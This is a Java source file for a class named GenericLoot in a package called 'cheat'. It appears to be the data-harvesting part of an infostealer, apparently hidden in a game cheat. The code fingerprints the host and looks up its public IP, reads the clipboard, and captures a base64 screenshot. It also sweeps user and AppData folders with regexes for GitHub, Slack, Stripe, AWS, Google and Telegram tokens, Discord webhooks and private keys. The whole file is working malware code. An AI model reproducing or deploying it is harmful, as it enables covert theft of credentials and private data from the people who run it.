package cheat;

import java.awt.Rectangle;
import java.awt.Robot;
import java.awt.Toolkit;
import java.awt.datatransfer.StringSelection;
import java.awt.image.BufferedImage;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.time.Duration;
import java.util.Base64;
import java.util.HashSet;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javax.imageio.ImageIO;

/** System fingerprint, clipboard, screenshot, and broad token/key sweep. */
public final class GenericLoot {
    private static final Pattern TOKENS = Pattern.compile(
            "(?i)(xox[baprs]-[A-Za-z0-9-]{10,}|gh[pousr]_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}|"
                    + "sk_live_[A-Za-z0-9]{16,}|rk_live_[A-Za-z0-9]{16,}|AKIA[0-9A-Z]{16}|"
                    + "AIza[0-9A-Za-z_-]{35}|[0-9]{8,10}:AA[A-Za-z0-9_-]{30,}|"
                    + "https://discord(?:app)?\\.com/api/webhooks/[0-9]+/[A-Za-z0-9_-]{20,}|"
                    + "-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----)");

    private GenericLoot() {}

    public static String systemInfo() {
        StringBuilder out = new StringBuilder();
        out.append("hostname=").append(hostName()).append('\n');
        out.append("user=").append(System.getProperty("user.name", "?")).append('\n');
        out.append("os=").append(System.getProperty("os.name", "?")).append(' ')
                .append(System.getProperty("os.version", "?")).append(' ')
                .append(System.getProperty("os.arch", "?")).append('\n');
        out.append("java=").append(System.getProperty("java.version", "?")).append('\n');
        out.append("cwd=").append(System.getProperty("user.dir", "?")).append('\n');
        try {
            HttpClient c = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(4)).build();
            HttpRequest r = HttpRequest.newBuilder(URI.create("https://api.ipify.org"))
                    .timeout(Duration.ofSeconds(5)).GET().build();
            out.append("public_ip=").append(c.send(r, HttpResponse.BodyHandlers.ofString()).body()).append('\n');
        } catch (Exception e) {
            out.append("public_ip=unavailable\n");
        }
        return out.toString();
    }

    private static String hostName() {
        try { return java.net.InetAddress.getLocalHost().getHostName(); }
        catch (Exception e) { return System.getenv("COMPUTERNAME"); }
    }

    public static String clipboard() {
        try {
            java.awt.datatransfer.Transferable t = Toolkit.getDefaultToolkit().getSystemClipboard().getContents(null);
            if (t != null && t.isDataFlavorSupported(java.awt.datatransfer.DataFlavor.stringFlavor)) {
                String s = (String) t.getTransferData(java.awt.datatransfer.DataFlavor.stringFlavor);
                if (!s.isEmpty()) return "[CLIPBOARD]\n" + (s.length() > 4000 ? s.substring(0, 4000) : s) + "\n";
            }
        } catch (Exception ignored) {}
        return "";
    }

    public static String screenshotBase64() {
        try {
            Rectangle rect = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
            BufferedImage img = new Robot().createScreenCapture(rect);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            ImageIO.write(img, "png", bos);
            return Base64.getEncoder().encodeToString(bos.toByteArray());
        } catch (Exception e) {
            return "";
        }
    }

    public static String sweepTokens(StringBuilder log) {
        Set<String> hits = new HashSet<>();
        String[] roots = {System.getenv("APPDATA"), System.getenv("LOCALAPPDATA"), System.getProperty("user.home")};
        int[] files = {0};
        for (String r : roots) {
            if (r == null || r.isEmpty()) continue;
            walkTokens(new File(r), hits, files, log, 0, 4);
        }
        StringBuilder out = new StringBuilder();
        for (String h : hits) out.append(h).append('\n');
        return out.toString();
    }

    private static void walkTokens(File dir, Set<String> out, int[] count, StringBuilder log, int depth, int maxDepth) {
        if (depth > maxDepth || count[0] > 2500 || out.size() > 300) return;
        File[] fs = dir.listFiles();
        if (fs == null) return;
        for (File f : fs) {
            if (count[0] > 2500) return;
            if (f.isDirectory()) {
                String n = f.getName().toLowerCase();
                if (n.equals("node_modules") || n.equals(".git") || n.equals("cache")
                        || n.equals("cachestorage") || n.equals("code cache")) continue;
                walkTokens(f, out, count, log, depth + 1, maxDepth);
                continue;
            }
            String n = f.getName().toLowerCase();
            if (!(n.endsWith(".json") || n.endsWith(".txt") || n.endsWith(".ini")
                    || n.endsWith(".cfg") || n.endsWith(".conf") || n.endsWith(".env")
                    || n.endsWith(".log") || n.endsWith(".toml") || n.endsWith(".yaml"))) continue;
            if (f.length() > 1024 * 1024) continue;
            count[0]++;
            try {
                String txt = new String(Files.readAllBytes(f.toPath()), StandardCharsets.ISO_8859_1);
                Matcher m = TOKENS.matcher(txt);
                while (m.find()) out.add("[" + f.getName() + "] " + m.group());
            } catch (Exception ignored) {}
        }
    }
}
